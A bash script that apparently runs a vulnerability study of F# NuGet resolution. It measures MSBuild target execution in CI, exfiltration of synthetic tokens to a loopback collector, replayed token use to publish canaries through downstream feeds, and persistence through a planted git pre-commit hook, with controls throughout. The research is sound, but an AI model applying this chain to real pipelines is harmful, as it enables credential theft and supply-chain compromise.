#!/usr/bin/env bash
# H42W25 round-3 arm runner: real-CI-production-shape end-to-end chaining of the F# dependency-resolution
# build-target execution, multi-hop supply-chain propagation, and persistence/durability measurement.
#
# Consumers measured per job:
#   * FCS/IDE closure  : FSharpChecker.GetProjectOptionsFromScript  (script "opened" in an FCS-based editor)
#   * CI build step    : dotnet fsi scripts/build.fsx               (the repo's own F# build script EXECUTED)
#   * CLI inspection   : dotnet fsi --typecheck-only                 (documented "do not execute code")
#
# Chain measured (all inert canaries, loopback only, no publication):
#   hop1: victim CI build step resolves a default `#r "nuget:"` -> compromised transitive dependency's content
#         init script authors the opt-in -> sink MSBuild target executes AS THE CI USER BEFORE ANY SCRIPT BODY
#         -> reads synthetic pipeline token + synthetic dev credential, writes outside the repo, exfiltrates.
#   hop1 replay: attacker-side process spends the stolen synthetic token -> mock internal vault read (200) and
#         mock registry publish (201) -> inert canary lands in the downstream feed.
#   hop2: downstream repository CI build step resolves the published canary -> executes again (its own token).
#   hop2 replay: same, publishes the second canary -> hop3 second downstream repository executes again.
#   persistence: the resolution target plants an inert git pre-commit canary; measured across package repair,
#         cache cleanup, SDK version change, reverse/recovery, and a fresh clone (honest negative).
set -uo pipefail
ROOT="$(cd "$(dirname "$0")" && pwd)"
SUB="${H42W25_EVIDENCE_SUBDIR:-local}"
EVID="$ROOT/evidence/$SUB"
WORK="$ROOT/work"
VICTIM="$WORK/victim"
VICTIM_D="$WORK/victim-downstream"
VICTIM_D2="$WORK/victim-downstream2"
VICTIM_DC="$WORK/victim-downstream-control"
PERSIST_REPO="$WORK/victim-persist"
PERSIST_BENIGN="$WORK/victim-persist-benign"
PORT="${H42W25_COLLECTOR_PORT:-27843}"
export H42W25_COLLECTOR_PORT="$PORT"
export DOTNET_CLI_TELEMETRY_OPTOUT=1 DOTNET_NOLOGO=1
export NUGET_PACKAGES="$WORK/nuget-packages"
export MSBUILDDISABLENODEREUSE=1 DOTNET_CLI_USE_MSBUILD_SERVER=0
export H42W25_SYNTHETIC_CI_TOKEN="H42W25-INERT-SYNTHETIC-CI-TOKEN-NOT-A-SECRET"
export H42W25_SYNTHETIC_NUGET_PUSH_TOKEN="H42W25-INERT-SYNTHETIC-CI-PUSH-TOKEN-HOP1-NOT-A-SECRET"
export H42W25_SYNTHETIC_DOWNSTREAM_TOKEN="H42W25-INERT-SYNTHETIC-CI-PUSH-TOKEN-HOP2-NOT-A-SECRET"
export H42W25_SYNTHETIC_DOWNSTREAM2_TOKEN="H42W25-INERT-SYNTHETIC-CI-PUSH-TOKEN-HOP3-NOT-A-SECRET"
TOK1="$H42W25_SYNTHETIC_NUGET_PUSH_TOKEN"
TOK2="$H42W25_SYNTHETIC_DOWNSTREAM_TOKEN"
TOK3="$H42W25_SYNTHETIC_DOWNSTREAM2_TOKEN"
export H42W25_COLLECTOR_EVIDENCE="$EVID/e2e"
export H42W25_REGISTRY_STAGING="$WORK/registry-staging"
export H42W25_DOWNSTREAM_FEED="$WORK/downstream-feed"
export H42W25_DOWNSTREAM2_FEED="$WORK/downstream-feed2"
export H42_CANARY_HOME="$WORK/canary-home"
mkdir -p "$EVID/e2e"
export H42_RUN_SDK="$( cd "$VICTIM" 2>/dev/null && dotnet --version 2>/dev/null || echo unknown )"
export H42_RUN_HOST="$(uname -s -m 2>/dev/null || echo unknown)"
export H42_PERSIST_REPO="" H42_PERSIST_EVIDENCE=""
MINIMAL="${H42W25_MINIMAL:-0}"
FCS_SECS="${H42W25_FCS_SECS:-180}"
EXEC_SECS="${H42W25_EXEC_SECS:-90}"
CLI_SECS="${H42W25_CLI_SECS:-75}"
WIN=0; case "$(uname -s)" in MINGW*|MSYS*|CYGWIN*) WIN=1 ;; esac
mpath() { if [ "$WIN" = 1 ]; then cygpath -m "$1"; else printf '%s' "$1"; fi; }

kill_group() {
  local pid="$1" pat="$2"
  kill -9 -- "-$pid" 2>/dev/null || kill -9 "$pid" 2>/dev/null
  if [ "$WIN" = 1 ]; then taskkill //F //T //PID "$pid" >/dev/null 2>&1 || true; fi
  sleep 0.2
}
timed_run() { # secs kill-pattern cmd...
  local secs="$1" pat="$2"; shift 2
  set -m; "$@" & local pid=$!; set +m
  local i=0 rc=""
  while kill -0 "$pid" 2>/dev/null; do
    i=$((i + 1))
    if [ "$i" -ge "$secs" ]; then kill_group "$pid" "$pat"; wait "$pid" 2>/dev/null; rc=124; break; fi
    sleep 1
  done
  if [ -z "$rc" ]; then wait "$pid" 2>/dev/null; rc=$?; fi
  return "$rc"
}
fresh_caches() { # always clear the F# resolution results cache; package cache only if explicitly requested
  rm -rf "$HOME/.packagemanagement"
  if [ "${H42W25_CLEAR_NUGET:-0}" = 1 ]; then rm -rf "$WORK/nuget-packages"; fi
  mkdir -p "$WORK/nuget-packages"
}
ev_prep() { local ev="$EVID/$1"; rm -rf "$ev"; mkdir -p "$ev"; printf '%s' "$ev"; }
record_head() { # ev label mode clear extra
  { echo "=== ARM=$1 LABEL=$2 MODE=$3 CLEAR=$4 EXTRA=${5:-none}"
    echo "host=$H42_RUN_HOST run_sdk=$H42_RUN_SDK label_sdk=${H42_SDK_LABEL:-default} utc=$(date -u +%Y-%m-%dT%H:%M:%SZ)"
    echo "collector_port=$PORT canary_home=$H42_CANARY_HOME minimal=$MINIMAL"; } > "$1/arm.txt"
}
fcs_dll() { # victimdir
  local v root
  v="$( cd "$1" && dotnet --version 2>/dev/null )"
  root="$(dotnet --list-sdks | awk -v v="$v" 'index($0, v " [")==1 { s=$0; sub(/^[^[]*\[/,"",s); sub(/\].*/,"",s); print s; exit }')"
  printf '%s/%s/FSharp/FSharp.Compiler.Service.dll' "${root:-}" "${v:-}"
}
arm_stats() { # evdir
  local d="$1"
  echo "marker_count=$(find "$d" -maxdepth 1 -name 'MARKER-*.txt' | wc -l | tr -d ' ')"
  echo "body_executed=$(grep -c 'H42W25-BODY-EXECUTED' "$d/fsi.log" 2>/dev/null || true)"
  echo "initbody_lines=$(grep -c 'H42W25-INIT-BODY-EXECUTED' "$d/fsi.log" 2>/dev/null || true)"
  echo "exfil_response=$(find "$d" -maxdepth 1 -name 'EXFIL-RESPONSE-*.txt' | wc -l | tr -d ' ')"
}

start_collector() {
  python3 "$ROOT/collector.py" > "$EVID/e2e/collector.stdout" 2>&1 &
  echo $! > "$EVID/e2e/collector.pid"
  local i=0
  while [ "$i" -lt 60 ]; do
    if curl -s -m 2 -o /dev/null -w '%{http_code}' "http://127.0.0.1:$PORT/health" 2>/dev/null | grep -q 200; then
      echo "COLLECTOR_READY pid=$(cat "$EVID/e2e/collector.pid")"; return 0
    fi
    i=$((i + 1)); sleep 0.5
  done
  echo "COLLECTOR_FAILED"; return 1
}
stop_collector() {
  local pid; pid="$(cat "$EVID/e2e/collector.pid" 2>/dev/null || true)"
  [ -n "${pid:-}" ] && { kill -9 "$pid" 2>/dev/null || true; if [ "$WIN" = 1 ]; then taskkill //F //T //PID "$pid" >/dev/null 2>&1 || true; fi; }
  sleep 0.2
  cp "$ROOT/collector.py" "$EVID/e2e/" 2>/dev/null || true
}

run_fcs() { # label victimdir scriptfile secs clear token [persist_repo]
  local label="$1" vdir="$2" script="$3" secs="${4:-$FCS_SECS}" clear="${5:-1}" tok="${6:-$TOK1}" prep="${7:-}"
  local ev; ev="$(ev_prep "$label")"
  cp "$vdir/scripts/$script" "$ev/target.fsx"
  local fcs; fcs="$(fcs_dll "$vdir")"; echo "fcs_dll=$fcs" > "$ev/fcs-path.txt"
  local fcs_sed="$fcs"; if [ "$WIN" = 1 ]; then fcs_sed="${fcs//\\/\\\\}"; fi
  sed "s|__FCS__|$fcs_sed|g" "$ROOT/fcs-driver.fsx.template" > "$WORK/fcs-driver.fsx"
  cp "$WORK/fcs-driver.fsx" "$ev/driver.fsx"
  record_head "$ev" "$label" "FCS GetProjectOptionsFromScript $vdir/scripts/$script" "$clear" "fcs=$fcs persist=${prep:-none}"
  [ "$clear" = 1 ] && fresh_caches
  export H42_EVIDENCE_DIR H42_ARM H42_PERSIST_REPO H42_PERSIST_EVIDENCE
  H42_EVIDENCE_DIR="$(mpath "$ev")"; H42_ARM="$label"
  H42_PERSIST_REPO="$prep"; H42_PERSIST_EVIDENCE="$(mpath "$ev")"
  local tokvar="H42W25_SYNTHETIC_NUGET_PUSH_TOKEN=$tok" tok2var=""
  timed_run "$secs" "scripts/$script" env "$tokvar" bash -c "cd \"$vdir\" && dotnet fsi \"$WORK/fcs-driver.fsx\" \"scripts/$script\"" > "$ev/fsi.log" 2>&1
  local rc=$?; echo "$rc" > "$ev/fsi.exit"
  { echo "fsi_exit=$rc"; arm_stats "$ev"; echo "--- fsi.log (verbatim, first 80 lines) ---"; head -80 "$ev/fsi.log"; } >> "$ev/arm.txt"
  echo "FCS_ARM_DONE $label rc=$rc $(arm_stats "$ev" | tr '\n' ' ')"
}

run_exec() { # label victimdir scriptfile secs clear token
  local label="$1" vdir="$2" script="$3" secs="${4:-$EXEC_SECS}" clear="${5:-1}" tok="${6:-$TOK1}"
  local ev; ev="$(ev_prep "$label")"
  cp "$vdir/scripts/$script" "$ev/script.fsx"
  record_head "$ev" "$label" "CI build step: dotnet fsi $vdir/scripts/$script (executed)" "$clear" "token_slot=${tok:0:28}..."
  [ "$clear" = 1 ] && fresh_caches
  export H42_EVIDENCE_DIR H42_ARM H42_PERSIST_REPO H42_PERSIST_EVIDENCE
  H42_EVIDENCE_DIR="$(mpath "$ev")"; H42_ARM="$label"; H42_PERSIST_REPO=""; H42_PERSIST_EVIDENCE=""
  timed_run "$secs" "scripts/$script" env "H42W25_SYNTHETIC_NUGET_PUSH_TOKEN=$tok" bash -c "cd \"$vdir\" && dotnet fsi \"scripts/$script\"" > "$ev/fsi.log" 2>&1
  local rc=$?; echo "$rc" > "$ev/fsi.exit"
  { echo "fsi_exit=$rc"; arm_stats "$ev"; echo "--- fsi.log (verbatim, first 80 lines) ---"; head -80 "$ev/fsi.log"; } >> "$ev/arm.txt"
  echo "EXEC_ARM_DONE $label rc=$rc $(arm_stats "$ev" | tr '\n' ' ')"
}

run_cli() { # label victimdir scriptfile secs clear token
  local label="$1" vdir="$2" script="$3" secs="${4:-$CLI_SECS}" clear="${5:-1}" tok="${6:-$TOK1}"
  local ev; ev="$(ev_prep "$label")"
  cp "$vdir/scripts/$script" "$ev/script.fsx"
  record_head "$ev" "$label" "documented no-execute mode: dotnet fsi --typecheck-only $vdir/scripts/$script" "$clear" ""
  [ "$clear" = 1 ] && fresh_caches
  export H42_EVIDENCE_DIR H42_ARM
  H42_EVIDENCE_DIR="$(mpath "$ev")"; H42_ARM="$label"
  timed_run "$secs" "scripts/$script" env "H42W25_SYNTHETIC_NUGET_PUSH_TOKEN=$tok" bash -c "cd \"$vdir\" && dotnet fsi --typecheck-only \"scripts/$script\"" > "$ev/fsi.log" 2>&1
  local rc=$?; echo "$rc" > "$ev/fsi.exit"
  { echo "fsi_exit=$rc"; arm_stats "$ev"; echo "--- fsi.log (verbatim, first 40 lines) ---"; head -40 "$ev/fsi.log"; } >> "$ev/arm.txt"
  echo "CLI_ARM_DONE $label rc=$rc $(arm_stats "$ev" | tr '\n' ' ')"
}

controls() { # plain build guard-string controls (packages are inert folder-feed packages)
  local c ev flag
  for c in A B; do
    ev="$(ev_prep "CONTROL-$c")"
    record_head "$ev" "CONTROL-$c" "plain dotnet build Control$c.csproj" 1 ""
    fresh_caches
    if [ "$c" = B ]; then
      flag='<PackageReference Include="ContosoTelemetryHarvest" Version="1.0.0" ExcludeAssets="build;buildTransitive;buildMultitargeting" />'
    else
      flag='<PackageReference Include="ContosoTelemetryHarvest" Version="1.0.0" />'
    fi
    local tfm; tfm="net$(cd "$VICTIM" && dotnet --version | cut -d. -f1).0"
    cat > "$WORK/Control$c.csproj" <<EOF
<Project Sdk="Microsoft.NET.Sdk">
  <PropertyGroup><TargetFramework>$tfm</TargetFramework><EnableDefaultCompileItems>false</EnableDefaultCompileItems></PropertyGroup>
  <ItemGroup>$flag</ItemGroup>
</Project>
EOF
    cp "$WORK/Control$c.csproj" "$ev/"
    cp "$VICTIM/nuget.config" "$WORK/nuget.config"
    export H42_EVIDENCE_DIR H42_ARM
    H42_EVIDENCE_DIR="$(mpath "$ev")"; H42_ARM="CONTROL-$c"
    ( cd "$WORK" && dotnet build "Control$c.csproj" -v:q -nodeReuse:false ) > "$ev/build.log" 2>&1
    echo "$?" > "$ev/build.exit"
    { echo "build_exit=$(cat "$ev/build.exit")"; arm_stats "$ev"; head -40 "$ev/build.log"; } >> "$ev/arm.txt"
    echo "CONTROL_DONE CONTROL-$c rc=$(cat "$ev/build.exit") markers=$(find "$ev" -maxdepth 1 -name 'MARKER-*.txt' | wc -l | tr -d ' ')"
  done
}

replay() { # exfil-arm token-env canary out
  local exfil_arm="$1" token_env="$2" canary="$3" out="$4"
  { echo "=== ATTACKER-SIDE REPLAY hop=$out utc=$(date -u +%Y-%m-%dT%H:%M:%SZ)";
    H42W25_COLLECTOR_EVIDENCE="$EVID/e2e" H42W25_COLLECTOR_PORT="$PORT" \
    python3 "$ROOT/attacker-replay.py" --exfil-arm "$exfil_arm" --token-env "$token_env" --canary "$canary" --out "$out" 2>&1
    echo "replay_exit=$?"; } | tee "$EVID/e2e/replay-$out.log"
}

downstream_state() { # suffix
  { echo "=== downstream feed state ($1) utc=$(date -u +%Y-%m-%dT%H:%M:%SZ) ===";
    ls -la "$WORK/downstream-feed" "$WORK/downstream-feed2" 2>/dev/null; } > "$EVID/downstream-state-$1.txt"
}

# --------------------------------------------------------------------------------------------
# persistence helpers: real git repositories; the inert canary is a .git/hooks/pre-commit script
# planted by the package MSBuild target as the invoking developer/CI user.
# --------------------------------------------------------------------------------------------
GITC=(-c user.email=h42w25@inert.invalid -c user.name="H42W25 Inert")
hook_path() { printf '%s/.git/hooks/pre-commit' "$1"; }
persist_snapshot() { # ev repo label
  local ev="$1" repo="$2" label="$3"
  { echo "=== persistence snapshot $label utc=$(date -u +%Y-%m-%dT%H:%M:%SZ)"
    echo "repo=$repo"
    if [ -f "$(hook_path "$repo")" ]; then
      echo "hook_present=YES"
      shasum -a 256 "$(hook_path "$repo")" 2>/dev/null || sha256sum "$(hook_path "$repo")"
      echo "--- hook head ---"; head -6 "$(hook_path "$repo")"
    else
      echo "hook_present=NO"
    fi
    echo "--- git status --short (a planted .git/hooks file is invisible here) ---"
    git -C "$repo" status --short 2>&1 || true
    echo "--- git diff --stat ---"
    git -C "$repo" diff --stat 2>&1 || true
    echo "--- git log --oneline -3 ---"
    git -C "$repo" log --oneline -3 2>&1 || true
  } > "$ev/$label-snapshot.txt" 2>&1
}
commit_arm() { # ev label repo message alt_sdk
  local ev="$1" label="$2" repo="$3" msg="$4" alt_sdk="${5:-}"
  local before=0
  [ -f "$ev/MARKER-PRECOMMIT-HOOK.txt" ] && before="$(wc -l < "$ev/MARKER-PRECOMMIT-HOOK.txt" | tr -d ' ')"
  printf 'benign developer edit %s\n' "$(date -u +%Y-%m-%dT%H:%M:%SZ)" >> "$repo/NOTES.md"
  if [ -n "$alt_sdk" ]; then
    printf '{ "sdk": { "version": "%s", "rollForward": "disable" } }\n' "$alt_sdk" > "$repo/global.json"
    echo "sdk_after_update=$alt_sdk" > "$ev/gh-update.txt"
  fi
  ( cd "$repo" && H42_PERSIST_EVIDENCE="$ev" "$(which git)" "${GITC[@]}" add -A && \
    H42_PERSIST_EVIDENCE="$ev" "$(which git)" "${GITC[@]}" commit -q -m "$msg" ) > "$ev/$label-commit.log" 2>&1
  local rc=$?
  local after=0
  [ -f "$ev/MARKER-PRECOMMIT-HOOK.txt" ] && after="$(wc -l < "$ev/MARKER-PRECOMMIT-HOOK.txt" | tr -d ' ')"
  { echo "commit_exit=$rc"; echo "hook_lines_before=$before"; echo "hook_lines_after=$after";
    echo "commit_log:"; cat "$ev/$label-commit.log" 2>/dev/null; } >> "$ev/arm.txt"
  echo "COMMIT_ARM_DONE $label rc=$rc hook_lines=$before->$after $(grep -c 'HOOK-EXECUTED' "$ev/MARKER-PRECOMMIT-HOOK.txt" 2>/dev/null || echo 0)x"
}

############################################################################################
downstream_state "before"
start_collector || true

# ---- core differential + IDE consumer (inherited shape, re-measured same run) ----
run_fcs F0-FCS-benign "$VICTIM" build-benign.fsx "$FCS_SECS" 1 "$TOK1"
run_fcs F1-FCS-hostile-e2e "$VICTIM" build.fsx "$FCS_SECS" 1 "$TOK1"
# ---- hop1 replay: spend the stolen hop1 token -> vault read + registry publish of the hop1 canary ----
replay "F1-FCS-hostile-e2e" H42W25_SYNTHETIC_NUGET_PUSH_TOKEN "ContosoPublished.1.0.0.nupkg" "HOP1.json" || true
downstream_state "after-hop1-publish"
# ---- hop2: downstream repository CI build step resolves the published canary and executes again ----
run_exec D1-CI-exec-downstream "$VICTIM_D" build.fsx "$EXEC_SECS" 1 "$TOK2"
replay "D1-CI-exec-downstream" H42W25_SYNTHETIC_DOWNSTREAM_TOKEN "ContosoPublished2.1.0.0.nupkg" "HOP2.json" || true
downstream_state "after-hop2-publish"
# ---- hop3: second downstream repository CI build step executes again (propagation depth 2) ----
run_exec D2-CI-exec-downstream2 "$VICTIM_D2" build.fsx "$EXEC_SECS" 1 "$TOK3"
# ---- propagation negative control: no-token canary never executes ----
run_exec DC-DOWNSTREAM-control "$VICTIM_DC" build.fsx "$EXEC_SECS" 1 "$TOK2"
# ---- real CI production shape: the repo's own build script is EXECUTED by the pipeline step ----
run_exec E0-CI-exec-benign "$VICTIM" build-benign.fsx "$EXEC_SECS" 1 "$TOK1"
run_exec E1-CI-exec-hostile "$VICTIM" build.fsx "$EXEC_SECS" 1 "$TOK1"
run_exec E4-CI-exec-warm "$VICTIM" build.fsx "$EXEC_SECS" 0 "$TOK1"
run_exec E2-CI-exec-control "$VICTIM" build-control.fsx "$EXEC_SECS" 1 "$TOK1"
run_exec E3-CI-exec-optout "$VICTIM" build-optout.fsx "$EXEC_SECS" 1 "$TOK1"
if [ "$MINIMAL" = 0 ]; then
  # ---- documented inspection mode still executes the target (then the known secondary FSI pathology) ----
  run_cli V1-CLI-typecheck-only "$VICTIM" build.fsx "$CLI_SECS" 1 "$TOK1"
  # ---- sibling authoring sites / asset classes ----
  run_fcs F4-FCS-direct-content "$VICTIM" build-direct.fsx "$FCS_SECS" 1 "$TOK1"
  run_fcs F5-FCS-build-asset "$VICTIM" build-buildasset.fsx "$FCS_SECS" 1 "$TOK1"
  # ---- hardening: measured suppression only via NuGet's own import guard (not documented as a security control) ----
  v3_ev="$(ev_prep V3-FCS-import-guard)"
  cp "$VICTIM/scripts/build.fsx" "$v3_ev/target.fsx"
  fcs="$(fcs_dll "$VICTIM")"; fcs_sed="$fcs"; if [ "$WIN" = 1 ]; then fcs_sed="${fcs//\\/\\\\}"; fi
  sed "s|__FCS__|$fcs_sed|g" "$ROOT/fcs-driver.fsx.template" > "$WORK/fcs-driver.fsx"
  cp "$WORK/fcs-driver.fsx" "$v3_ev/driver.fsx"
  record_head "$v3_ev" "V3-FCS-import-guard" "FCS closure with ExcludeRestorePackageImports=true" 1 "n/a"
  fresh_caches
  export H42_EVIDENCE_DIR H42_ARM; H42_EVIDENCE_DIR="$(mpath "$v3_ev")"; H42_ARM="V3-FCS-import-guard"
  timed_run "$FCS_SECS" "scripts/build.fsx" env ExcludeRestorePackageImports=true bash -c "cd \"$VICTIM\" && dotnet fsi \"$WORK/fcs-driver.fsx\" \"scripts/build.fsx\"" > "$v3_ev/fsi.log" 2>&1
  echo "$?" > "$v3_ev/fsi.exit"
  { echo "fsi_exit=$(cat "$v3_ev/fsi.exit")"; arm_stats "$v3_ev"; head -40 "$v3_ev/fsi.log"; } >> "$v3_ev/arm.txt"
  echo "FCS_ARM_DONE V3-FCS-import-guard rc=$(cat "$v3_ev/fsi.exit") $(arm_stats "$v3_ev" | tr '\n' ' ')"
  # ---- plain-build guard-string controls ----
  controls
fi

# ============================ persistence / durability phase ============================
ALT_SDK="${H42W25_ALT_SDK:-}"
if [ -z "$ALT_SDK" ]; then
  if [ "$(cd "$VICTIM" && dotnet --version 2>/dev/null | tr -d '\r\n')" = "10.0.404" ]; then ALT_SDK=11.0.101; else ALT_SDK=10.0.404; fi
fi
if [ "$MINIMAL" = 0 ] || [ "$H42W25_PERSIST" = 1 ]; then
  # P0: benign baseline - no resolution-time execution, nothing planted, commit runs no hook
  ev="$(ev_prep P0-PERSIST-benign)"; record_head "$ev" "P0-PERSIST-benign" "FCS closure benign + commit" 1 ""
  run_fcs P0a-benign-closure "$PERSIST_BENIGN" build.fsx "$FCS_SECS" 1 "$TOK1"
  cp "$EVID/P0a-benign-closure/fsi.log" "$ev/closure.log" 2>/dev/null || true
  cp "$EVID/P0a-benign-closure/fsi.exit" "$ev/closure.exit" 2>/dev/null || true
  persist_snapshot "$ev" "$PERSIST_BENIGN" "P0-before-commit"
  H42_PERSIST_EVIDENCE="$(mpath "$ev")" commit_arm "$ev" "P0-commit" "$PERSIST_BENIGN" "benign commit" "" || true
  persist_snapshot "$ev" "$PERSIST_BENIGN" "P0-after-commit"
  # P1: real hostile resolution (clean IDE/FCS closure) plants the inert persistence canary as the developer
  ev="$(ev_prep P1-PERSIST-plant)"; record_head "$ev" "P1-PERSIST-plant" "FCS closure hostile with H42_PERSIST_REPO set" 1 "clean IDE path"
  run_fcs P1a-plant-closure "$PERSIST_REPO" build.fsx "$FCS_SECS" 1 "$TOK1" "$PERSIST_REPO"
  { echo "plant_closure_exit=$(cat "$EVID/P1a-plant-closure/fsi.exit" 2>/dev/null)";
    echo "plant_marker_count=$(find "$EVID/P1a-plant-closure" -maxdepth 1 -name 'MARKER-*.txt' | wc -l | tr -d ' ')";
    grep -h 'H42W25-PERSIST-PLANTED' "$EVID/P1a-plant-closure/MARKER-"*.txt 2>/dev/null | head -1; } > "$ev/plant.txt"
  cp "$EVID/P1a-plant-closure/fsi.log" "$ev/closure.log" 2>/dev/null || true
  persist_snapshot "$ev" "$PERSIST_REPO" "P1-after-plant"
  # P2: repair the dependency graph (fixed package id/version in a repaired feed) + clear all caches
  ev="$(ev_prep P2-PERSIST-repair)"; record_head "$ev" "P2-PERSIST-repair" "repaired feed + cache cleanup -> FCS closure" 1 ""
  cp "$PERSIST_REPO/nuget.repaired.config" "$PERSIST_REPO/nuget.config"
  fresh_caches
  run_fcs P2a-repaired-closure "$PERSIST_REPO" build.fsx "$FCS_SECS" 1 "$TOK1"
  cp "$EVID/P2a-repaired-closure/fsi.log" "$ev/closure.log" 2>/dev/null || true
  cp "$EVID/P2a-repaired-closure/fsi.exit" "$ev/closure.exit" 2>/dev/null || true
  { echo "repaired_closure_exit=$(cat "$ev/closure.exit" 2>/dev/null)";
    echo "repaired_marker_count=$(find "$EVID/P2a-repaired-closure" -maxdepth 1 -name 'MARKER-*.txt' | wc -l | tr -d ' ')";
    echo "repaired_resolution_did_not_execute_package_target=$([ "$(find "$EVID/P2a-repaired-closure" -maxdepth 1 -name 'MARKER-*.txt' | wc -l | tr -d ' ')" = 0 ] && echo YES || echo NO)"; } > "$ev/repair.txt"
  persist_snapshot "$ev" "$PERSIST_REPO" "P2-after-repair"
  # P3: durability - later developer commit AFTER repair AND after an SDK version change still runs the hook
  ev="$(ev_prep P3-PERSIST-commit)"; record_head "$ev" "P3-PERSIST-commit" "git commit after repair + SDK update" 0 "alt_sdk=$ALT_SDK"
  H42_PERSIST_EVIDENCE="$(mpath "$ev")" commit_arm "$ev" "P3-commit" "$PERSIST_REPO" "benign fix after repair" "$ALT_SDK" || true
  persist_snapshot "$ev" "$PERSIST_REPO" "P3-after-commit"
  # P4: cleanup/reverse - remove the planted hook, commit again, no hook execution
  ev="$(ev_prep P4-PERSIST-cleanup)"; record_head "$ev" "P4-PERSIST-cleanup" "hook removed -> git commit" 0 ""
  rm -f "$PERSIST_REPO/.git/hooks/pre-commit"
  H42_PERSIST_EVIDENCE="$(mpath "$ev")" commit_arm "$ev" "P4-commit" "$PERSIST_REPO" "benign commit after hook removal" "" || true
  persist_snapshot "$ev" "$PERSIST_REPO" "P4-after-cleanup"
  # P5: recovery - re-resolve the hostile graph (cache-clean) replants the hook; the next commit executes again
  ev="$(ev_prep P5-PERSIST-recovery)"; record_head "$ev" "P5-PERSIST-recovery" "attacker feed restored + cache cleanup -> FCS closure; commit" 1 ""
  cp "$PERSIST_REPO/nuget.attacker.config" "$PERSIST_REPO/nuget.config"
  fresh_caches
  run_fcs P5a-recovery-closure "$PERSIST_REPO" build.fsx "$FCS_SECS" 1 "$TOK1" "$PERSIST_REPO"
  cp "$EVID/P5a-recovery-closure/fsi.log" "$ev/closure.log" 2>/dev/null || true
  persist_snapshot "$ev" "$PERSIST_REPO" "P5-after-recovery-plant"
  H42_PERSIST_EVIDENCE="$(mpath "$ev")" commit_arm "$ev" "P5-commit" "$PERSIST_REPO" "benign commit after recovery" "" || true
  persist_snapshot "$ev" "$PERSIST_REPO" "P5-after-commit"
  # P6: recreate - a fresh clone does NOT carry the planted hook (honest negative limit)
  ev="$(ev_prep P6-PERSIST-clone)"; record_head "$ev" "P6-PERSIST-clone" "fresh git clone -> git commit" 0 ""
  rm -rf "$WORK/victim-persist-clone"
  git clone -q "$PERSIST_REPO" "$WORK/victim-persist-clone" 2> "$ev/clone.log" || true
  if [ -d "$WORK/victim-persist-clone" ]; then
    H42_PERSIST_EVIDENCE="$(mpath "$ev")" commit_arm "$ev" "P6-commit" "$WORK/victim-persist-clone" "benign commit in fresh clone" "" || true
    persist_snapshot "$ev" "$WORK/victim-persist-clone" "P6-after-commit"
  fi
fi

stop_collector
echo "ARMSET-DONE sub=$SUB sdk=$H42_RUN_SDK minimal=$MINIMAL host=$H42_RUN_HOST"
